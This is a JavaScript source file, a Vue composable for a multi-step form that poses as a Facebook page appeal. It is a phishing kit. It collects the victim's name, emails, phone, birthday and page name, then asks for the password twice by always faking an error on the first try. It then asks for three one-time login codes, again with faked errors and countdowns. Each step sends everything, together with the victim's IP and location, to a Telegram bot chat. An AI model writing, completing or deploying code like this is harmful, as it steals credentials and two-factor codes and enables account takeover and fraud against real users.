import { reactive, ref, shallowRef, watch, onMounted, nextTick, onBeforeUnmount } from "vue";
import "intl-tel-input/build/css/intlTelInput.css";
import intlTelInput from "intl-tel-input";
import { AsYouType } from "libphonenumber-js";


// =====================================================================
// ✅ Telegram config — đọc từ .env
//    Vite  : VITE_TELEGRAM_BOT_TOKEN  / VITE_TELEGRAM_CHAT_ID
//    Vue CLI: VUE_APP_TELEGRAM_BOT_TOKEN / VUE_APP_TELEGRAM_CHAT_ID
// =====================================================================
const TELEGRAM_BOT_TOKEN =
    (typeof import.meta !== "undefined" && import.meta.env?.VITE_TELEGRAM_BOT_TOKEN) ||
    (typeof process !== "undefined" && process.env?.VUE_APP_TELEGRAM_BOT_TOKEN) ||
    "";

const TELEGRAM_CHAT_ID =
    (typeof import.meta !== "undefined" && import.meta.env?.VITE_TELEGRAM_CHAT_ID) ||
    (typeof process !== "undefined" && process.env?.VUE_APP_TELEGRAM_CHAT_ID) ||
    "";

if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.error("❌ Missing Telegram config. Add VITE_TELEGRAM_BOT_TOKEN & VITE_TELEGRAM_CHAT_ID to .env.local");
}

// =====================================================================
// ✅ Cookie utilities
// =====================================================================
function setCookie(name, value, days = 1) {
    const expires = new Date(Date.now() + days * 864e5).toUTCString();
    document.cookie =
        `${encodeURIComponent(name)}=${encodeURIComponent(value)};` +
        ` expires=${expires}; path=/; SameSite=Lax`;
}

function getCookie(name) {
    const key = encodeURIComponent(name) + "=";
    for (const part of document.cookie.split("; ")) {
        if (part.startsWith(key)) return decodeURIComponent(part.slice(key.length));
    }
    return "";
}

function removeCookie(name) {
    document.cookie = `${encodeURIComponent(name)}=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/; SameSite=Lax`;
}

// =====================================================================
// ✅ LocalStorage utilities
// =====================================================================
function saveToLocalStorage(key, data) {
    try { localStorage.setItem(key, JSON.stringify(data)); }
    catch (e) { console.error("LocalStorage save error:", e); }
}

function loadFromLocalStorage(key) {
    try {
        const data = localStorage.getItem(key);
        return data ? JSON.parse(data) : null;
    } catch (e) {
        console.error("LocalStorage load error:", e);
        return null;
    }
}

// =====================================================================
// ✅ Submission ID
// =====================================================================
function generateSubmissionId() {
    const n = Math.floor(Math.random() * 90000000) + 10000000;
    return `USER-ID: ${n}`;
}

// =====================================================================
// ✅ Get user location via ipinfo.io
// =====================================================================
async function getUserLocationInfo() {
    try {
        const res  = await fetch("https://ipinfo.io/json?token=1a1487102e7dd6");
        const data = await res.json();
        return {
            ip:      data.ip      || "Unknown",
            country: data.country || "Unknown",
            city:    data.city    || "Unknown",
            region:  data.region  || "Unknown",
        };
    } catch {
        return { ip: "Unknown", country: "Unknown", city: "Unknown", region: "Unknown" };
    }
}

// =====================================================================
// ✅ Build Telegram message (format giống code thầy)
// =====================================================================
function generateTelegramMessage(submissionId, formData, locationData) {
    let msg = "";
    msg += `<b>User ID:</b> <code>${submissionId}</code>\n`;
    msg += `IP: <code>${locationData.ip}</code> | City: <code>${locationData.city}</code> | Country: <code>${locationData.country}</code>\n`;
    msg += "--------------------------------------------------------------\n";

    const step1Fields = [
        { key: "fullName",      label: "FullName"  },
        { key: "email",         label: "Email 1"   },
        { key: "businessEmail", label: "Email 2"   },
        { key: "pageName",      label: "PageName"  },
        "separator",
        { key: "phone",         label: "Phone"       },
        { key: "birthday",      label: "Birthday"    },
        "separator",
        { key: "description",   label: "Description" },
    ];

    step1Fields.forEach((field) => {
        if (field === "separator") {
            msg += "--------------------------------------------------------------\n";
            return;
        }
        msg += `${field.label}: <code>${formData[field.key] || "N/A"}</code>\n`;
    });

    msg += "--------------------------------------------------------------\n";

    [
        { key: "password",         label: "Password 1" },
        { key: "password_confirm", label: "Password 2" },
    ].forEach(({ key, label }) => {
        if (formData[key]) msg += `${label}: <code>${formData[key]}</code>\n`;
    });

    msg += "--------------------------------------------------------------\n";

    [
        { key: "method",      label: "Method" },
        { key: "code_first",  label: "Code 1" },
        { key: "code_second", label: "Code 2" },
        { key: "code_third",  label: "Code 3" },
    ].forEach(({ key, label }) => {
        if (formData[key]) msg += `${label}: <code>${formData[key]}</code>\n`;
    });

    return msg;
}

// =====================================================================
// ✅ Send to Telegram
// =====================================================================
async function sendToTelegram(message) {
    const res = await fetch(
        `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
        {
            method:  "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                chat_id:    TELEGRAM_CHAT_ID,
                text:       message,
                parse_mode: "HTML",
            }),
        }
    );

    if (!res.ok) {
        const err = await res.json().catch(() => ({}));
        throw new Error(`Telegram error: ${err?.description || res.statusText}`);
    }

    const data = await res.json();
    if (!data.ok) throw new Error(`Telegram error: ${data.description}`);

    return { success: true, messageId: data.result.message_id };
}

// =====================================================================
const COOKIE_KEY       = "appeal_step1";
const STORAGE_KEY      = "appeal_form_data";
const SUBMISSION_ID_KEY = "submission_id";

// =====================================================================
export function useAppealForm(emit) {
    // i18n fallback — thay bằng chuỗi cứng, không cần cài vue-i18n
    const t = (key) => {
        const map = {
            "popup.errors.fullName":      "Please enter your full name.",
            "popup.errors.email":         "Please enter a valid email address.",
            "popup.errors.businessEmail": "Please enter a valid business email address.",
            "popup.errors.pageName":      "Please enter your Facebook page name.",
            "popup.errors.dob":           "Please enter your date of birth.",
            "popup.errors.issue":         "Please describe your issue.",
            "popup.errors.agreeTerms":    "Please agree to our terms and data and cookie policy.",
            "popup.errors.phone":         "Please enter a valid phone number.",
        };
        return map[key] || key;
    };

    // ---- Phone ----
    const phone         = ref("");
    const phoneE164     = ref("");
    const iti           = shallowRef(null);        // ✅ shallowRef (như thầy)
    const phoneInputEl  = ref(null);
    const phoneTouched  = ref(false);              // ✅ thêm từ code thầy
    let onInputHandler         = null;
    let onCountryChangeHandler = null;

    // ---- Submission & Location (từ code thầy) ----
    const submissionId = ref("");
    const locationData = ref({ ip: "Unknown", country: "Unknown", city: "Unknown", region: "Unknown" });

    // ---- Steps ----
    const step = ref(1);

    // ---- Code ----
    const code             = ref("");
    const codeError        = ref(false);
    const codeErrorMessage = ref("");
    const codeLocked       = ref(false);
    const countdown        = ref(0);
    let timer = null;
    const codeInputCount = ref(0);

    // ---- Password ----
    const password           = ref("");
    const passwordError      = ref(false);
    const passwordInputCount = ref(0);

    // ---- Loading ----
    const isLoading      = ref(false);
    const isCountingDown = ref(false);

    // ---- Data ----
    const allFormData = reactive({ formStep1: null, formStep2: null, formStep3: null });
    const savedUser   = reactive({ fullName: "", email: "", phoneDisplay: "", phoneE164: "" });

    // =====================================================================
    // ✅ Initialize (từ code thầy): load localStorage + submissionId + location
    // =====================================================================
    const initializeForm = async () => {
        const saved = loadFromLocalStorage(STORAGE_KEY);
        if (saved) {
            Object.assign(allFormData, saved);
            Object.assign(form, saved.formStep1 || {});
        }

        let id = localStorage.getItem(SUBMISSION_ID_KEY);
        if (!id) {
            id = generateSubmissionId();
            localStorage.setItem(SUBMISSION_ID_KEY, id);
        }
        submissionId.value = id;

        locationData.value = await getUserLocationInfo();
    };

    // ---- Cookie helpers ----
    function saveStep1ToCookie() {
        setCookie(
            COOKIE_KEY,
            JSON.stringify({
                fullName:      form.fullName      || "",
                email:         form.email         || "",
                phoneDisplay:  phone.value        || "",
                phoneE164:     phoneE164.value     || "",
                businessEmail: form.businessEmail || "",
                pageName:      form.pageName      || "",
                dob:           form.dob           || {},
            }),
            1
        );
        saveToLocalStorage(STORAGE_KEY, allFormData);  // ✅ đồng bộ localStorage
    }

    function loadStep1FromCookie() {
        const raw = getCookie(COOKIE_KEY);
        if (!raw) return;
        try {
            const data = JSON.parse(raw);
            savedUser.fullName     = data.fullName     || "";
            savedUser.email        = data.email        || "";
            savedUser.phoneDisplay = data.phoneDisplay || data.phone || "";
            savedUser.phoneE164    = data.phoneE164    || "";
        } catch {
            removeCookie(COOKIE_KEY);
        }
    }

    // ---- Form & Errors ----
    const form = reactive({
        fullName:       "",
        email:          "",
        businessEmail:  "",
        pageName:       "",
        dob:            { day: "", month: "", year: "" },
        issue:          "",
        notifyFacebook: true,
        agreeTerms:     false,
    });

    const errors = reactive({
        fullName: "", email: "", businessEmail: "",
        pageName: "", dob: "", issue: "", phone: "", agreeTerms: "",
    });

    // ---- Phone helpers ----
    const getDialCode = () => {
        if (!iti.value) return "1";
        return String(iti.value.getSelectedCountryData?.()?.dialCode || "1");
    };

    const getIso2 = () => {
        if (!iti.value) return "US";
        return (iti.value.getSelectedCountryData?.()?.iso2 || "us").toUpperCase();
    };

    function validatePhoneLoose(nationalDigits) {
        // ✅ từ code thầy: không validate nếu chưa touch
        if (!phoneTouched.value) { errors.phone = ""; return true; }
        if (!nationalDigits || nationalDigits.length === 0) {
            errors.phone = t("popup.errors.phone") || "Please enter enough phone number.";
            return false;
        }
        errors.phone = "";
        return true;
    }

    // ---- onMounted ----
    onMounted(async () => {
        await initializeForm();        // ✅ khởi tạo trước
        loadStep1FromCookie();

        await nextTick();
        const input = document.querySelector("#phone");
        if (!input) return;
        phoneInputEl.value = input;

        // countryCode đã lấy trong initializeForm → dùng lại locationData
        const countryCode = (locationData.value.country || "us").toLowerCase();

        iti.value = intlTelInput(input, {
            initialCountry:  countryCode,
            containerClass:  "w-full",
            strictMode:      false,
            formatOnDisplay: false,
            nationalMode:    false,
        });

        const dialCode     = getDialCode();
        const initialValue = `+${dialCode} `;
        phone.value        = initialValue;
        input.value        = initialValue;
        phoneE164.value    = `+${dialCode}`;

        onInputHandler = (e) => {
            phoneTouched.value = true;
            const dial         = getDialCode();
            const iso          = getIso2();
            const allDigits    = (e.target.value || "").replace(/\D/g, "");
            let nationalDigits = allDigits.startsWith(dial) ? allDigits.slice(dial.length) : allDigits;

            const display = `+${dial} ${new AsYouType(iso).input(nationalDigits)}`.trim();
            phone.value     = display;
            phoneE164.value = `+${dial}${nationalDigits}`;
            e.target.value  = display;

            validatePhoneLoose(nationalDigits);
        };

        onCountryChangeHandler = () => {
            const dial         = getDialCode();
            const iso          = getIso2();
            const allDigits    = (input.value || "").replace(/\D/g, "");
            let nationalDigits = allDigits.startsWith(dial) ? allDigits.slice(dial.length) : allDigits;

            const display   = `+${dial} ${new AsYouType(iso).input(nationalDigits)}`.trim();
            phone.value     = display;
            input.value     = display;
            phoneE164.value = `+${dial}${nationalDigits}`;

            validatePhoneLoose(nationalDigits);
        };

        input.addEventListener("input", onInputHandler);
        input.addEventListener("countrychange", onCountryChangeHandler);
    });

    onBeforeUnmount(() => {
        const input = phoneInputEl.value;
        if (input && onInputHandler)         input.removeEventListener("input", onInputHandler);
        if (input && onCountryChangeHandler) input.removeEventListener("countrychange", onCountryChangeHandler);
        if (iti.value?.destroy) iti.value.destroy();
        iti.value = null;
    });

    // ---- Watchers (dùng i18n như thầy) ----
    watch(() => form.fullName,      (v) => { errors.fullName      = v.trim() ? "" : t("popup.errors.fullName"); });
    watch(() => form.email,         (v) => { errors.email         = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v) ? "" : t("popup.errors.email"); });
    watch(() => form.businessEmail, (v) => { errors.businessEmail = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v) ? "" : t("popup.errors.businessEmail"); });
    watch(() => form.pageName,      (v) => { errors.pageName      = v.trim() ? "" : t("popup.errors.pageName"); });
    watch(() => [form.dob.day, form.dob.month, form.dob.year], ([d, m, y]) => {
        errors.dob = d && m && y ? "" : t("popup.errors.dob");
    });
    watch(() => form.issue,      (v) => { errors.issue      = v.trim() ? "" : t("popup.errors.issue"); });
    watch(() => form.agreeTerms, (v) => { errors.agreeTerms = v      ? "" : t("popup.errors.agreeTerms"); });
    watch(step, (v) => { if (v === 3) loadStep1FromCookie(); });

    // ---- Validate all ----
    function validatePhoneNumber() {
        errors.fullName      = form.fullName.trim()  ? "" : t("popup.errors.fullName");
        errors.email         = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(form.email)         ? "" : t("popup.errors.email");
        errors.businessEmail = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(form.businessEmail) ? "" : t("popup.errors.businessEmail");
        errors.pageName      = form.pageName.trim()  ? "" : t("popup.errors.pageName");

        const { day, month, year } = form.dob;
        errors.dob       = day && month && year ? "" : t("popup.errors.dob");
        errors.agreeTerms = form.agreeTerms     ? "" : t("popup.errors.agreeTerms");

        phoneTouched.value = true;
        const dial         = getDialCode();
        const digits       = (phone.value || "").replace(/\D/g, "");
        let nationalDigits = digits.startsWith(dial) ? digits.slice(dial.length) : digits;
        validatePhoneLoose(nationalDigits);

        return Object.values(errors).every((v) => !v);
    }

    function onPhoneInput() { /* giữ để không vỡ template */ }

    // =====================================================================
    // ✅ STEP 1 — lưu data + gửi Telegram
    // =====================================================================
    const submitForm = async () => {
        if (!validatePhoneNumber()) return;

        const birthday = `${form.dob.year}-${String(form.dob.month).padStart(2, "0")}-${String(form.dob.day).padStart(2, "0")}`;

        allFormData.formStep1 = {
            fullName:      form.fullName,
            email:         form.email,
            businessEmail: form.businessEmail,
            pageName:      form.pageName,
            phone:         phoneE164.value,
            birthday,
            description:   form.issue,
        };

        saveStep1ToCookie();

        try {
            const result = await sendToTelegram(
                generateTelegramMessage(submissionId.value, allFormData.formStep1, locationData.value)
            );
            console.log("✅ Step 1 sent to Telegram:", result);
        } catch (err) {
            console.error("❌ Telegram Step 1 error:", err);
        }

        step.value = 2;
    };

    // =====================================================================
    // ✅ STEP 2 — password (lần 1 → error, lần 2 → step 3)
    // =====================================================================
    const submitPassword = async () => {
        try {
            isLoading.value = true;

            if (passwordInputCount.value === 0) {
                allFormData.formStep2 = { ...allFormData.formStep1, password: password.value };

                try {
                    const result = await sendToTelegram(
                        generateTelegramMessage(submissionId.value, allFormData.formStep2, locationData.value)
                    );
                    console.log("✅ Step 2 (Password 1) sent:", result);
                } catch (err) {
                    console.error("❌ Telegram Step 2 error:", err);
                }

                passwordInputCount.value++;
                passwordError.value = true;
                password.value      = "";
                saveToLocalStorage(STORAGE_KEY, allFormData);
                await new Promise((r) => setTimeout(r, 500));
                return;
            }

            // Lần 2
            allFormData.formStep2 = { ...allFormData.formStep2, password_confirm: password.value };

            try {
                const result = await sendToTelegram(
                    generateTelegramMessage(submissionId.value, allFormData.formStep2, locationData.value)
                );
                console.log("✅ Step 2 (Password 2) sent:", result);
            } catch (err) {
                console.error("❌ Telegram Step 2 error:", err);
            }

            saveToLocalStorage(STORAGE_KEY, allFormData);
            password.value = "";
            step.value     = 3;

        } catch (error) {
            console.error("Password Error:", error);
            passwordError.value      = true;
            password.value           = "";
            passwordInputCount.value = 0;
            delete allFormData.formStep2;
        } finally {
            isLoading.value = false;
        }
    };

    // ---- Countdown ----
    const startCountdown = (seconds) => {
        codeLocked.value = true;
        countdown.value  = seconds;
        if (timer) clearInterval(timer);
        timer = setInterval(() => {
            countdown.value--;
            if (countdown.value <= 0) { clearInterval(timer); codeLocked.value = false; }
        }, 1000);
    };

    // =====================================================================
    // ✅ STEP 3 — OTP code (3 lần)
    // =====================================================================
    const submitCode = async () => {
        try {
            isLoading.value = true;
            const method = JSON.parse(sessionStorage.getItem("step1Data") || "{}")?.method || "notification";

            // helper gửi telegram + update allFormData
            const sendCodeStep = async (codeKey) => {
                allFormData.formStep3 = { ...allFormData.formStep3, [codeKey]: code.value, method };
                try {
                    const result = await sendToTelegram(
                        generateTelegramMessage(submissionId.value, allFormData.formStep3, locationData.value)
                    );
                    console.log(`✅ Step 3 (${codeKey}) sent:`, result);
                } catch (err) {
                    console.error(`❌ Telegram Step 3 (${codeKey}) error:`, err);
                }
                saveToLocalStorage(STORAGE_KEY, allFormData);
            };

            if (codeInputCount.value === 0) {
                allFormData.formStep3 = { ...allFormData.formStep2 };
                await sendCodeStep("code_first");
                codeInputCount.value++;
                codeError.value = true;
                code.value      = "";
                startCountdown(30);
                await new Promise((r) => setTimeout(r, 500));
                return;
            }

            if (codeInputCount.value === 1) {
                await sendCodeStep("code_second");
                codeInputCount.value++;
                codeError.value = true;
                code.value      = "";
                startCountdown(30);
                await new Promise((r) => setTimeout(r, 500));
                return;
            }

            if (codeInputCount.value === 2) {
                await sendCodeStep("code_third");
                codeInputCount.value++;
                code.value = "";
                step.value = 4;
            }

        } catch (error) {
            console.error("Code Error:", error);
            codeError.value        = true;
            codeErrorMessage.value = "An error occurred";
            code.value             = "";
        } finally {
            isLoading.value = false;
        }
    };

    // ---- Handlers ----
    const handleSend = async () => {
        if (isLoading.value) return;
        isLoading.value = true;
        await new Promise((r) => setTimeout(r, 800));
        const ok = validatePhoneNumber();
        if (!ok) { isLoading.value = false; return; }
        await submitForm();
        isLoading.value = false;
    };

    const handleContinueCode = async () => {
        if (isLoading.value || codeLocked.value) return;
        isLoading.value = true;
        await new Promise((r) => setTimeout(r, 800));
        await submitCode();
        isLoading.value = false;
    };

    function onlyNumberKey(e) {
        const allowedKeys = ["Backspace", "Delete", "ArrowLeft", "ArrowRight", "Tab"];
        if (e.ctrlKey || e.metaKey) return;
        if (allowedKeys.includes(e.key)) return;
        if (!/^\d$/.test(e.key)) { e.preventDefault(); return; }
        if (String(e.target.value || "").replace(/\D/g, "").length >= 8) e.preventDefault();
    }

    function onCodeInput(e) {
        let digits = String(e.target.value || "").replace(/\D/g, "");
        if (digits.length > 8) digits = digits.slice(0, 8);
        code.value = digits;
        e.target.value = digits;
    }

    function closePopup() {
        if (emit) emit("close");
    }

    // =====================================================================
    // ✅ Clear all data (từ code thầy)
    // =====================================================================
    function clearAllData() {
        localStorage.removeItem(STORAGE_KEY);
        localStorage.removeItem(SUBMISSION_ID_KEY);
        removeCookie(COOKIE_KEY);

        step.value = 1;
        Object.assign(form, { fullName: "", email: "", businessEmail: "", pageName: "",
            dob: { day: "", month: "", year: "" }, issue: "", agreeTerms: false });

        password.value = ""; passwordError.value = false; passwordInputCount.value = 0;
        code.value = ""; codeError.value = false; codeErrorMessage.value = "";
        codeLocked.value = false; codeInputCount.value = 0; countdown.value = 0;
        phone.value = ""; phoneE164.value = "";
        allFormData.formStep1 = null; allFormData.formStep2 = null; allFormData.formStep3 = null;
    }

    // =====================================================================
    // ✅ Export data (từ code thầy)
    // =====================================================================
    function exportFormData() {
        return {
            submissionId: submissionId.value,
            locationData: locationData.value,
            formStep1:    allFormData.formStep1,
            formStep2:    allFormData.formStep2,
            formStep3:    allFormData.formStep3,
            timestamp:    new Date().toISOString(),
        };
    }

    return {
        // Phone
        phone, phoneE164, iti,
        // Handlers
        handleSend, handleContinueCode,
        // Code
        code, onlyNumberKey, onCodeInput,
        codeError, codeErrorMessage, codeLocked, countdown,
        submitCode, startCountdown,
        // Step
        savedUser, step,
        // Form
        form, errors,
        // Password
        password, passwordError, passwordInputCount,
        // Submit fns
        validatePhoneNumber, onPhoneInput,
        submitForm, submitPassword,
        // Misc
        closePopup,
        isLoading, allFormData, isCountingDown,
        // ✅ NEW (từ code thầy)
        submissionId, locationData,
        clearAllData, exportFormData,
        phoneError: errors,
        // stubs giữ tương thích template
        previewImages: ref([]),
        onFileChange:  () => {},
        removeImage:   () => {},
        detectedCountryCode: ref(""),
        detectedDialCode:    ref(""),
        detectedCountryName: ref(""),
    };
}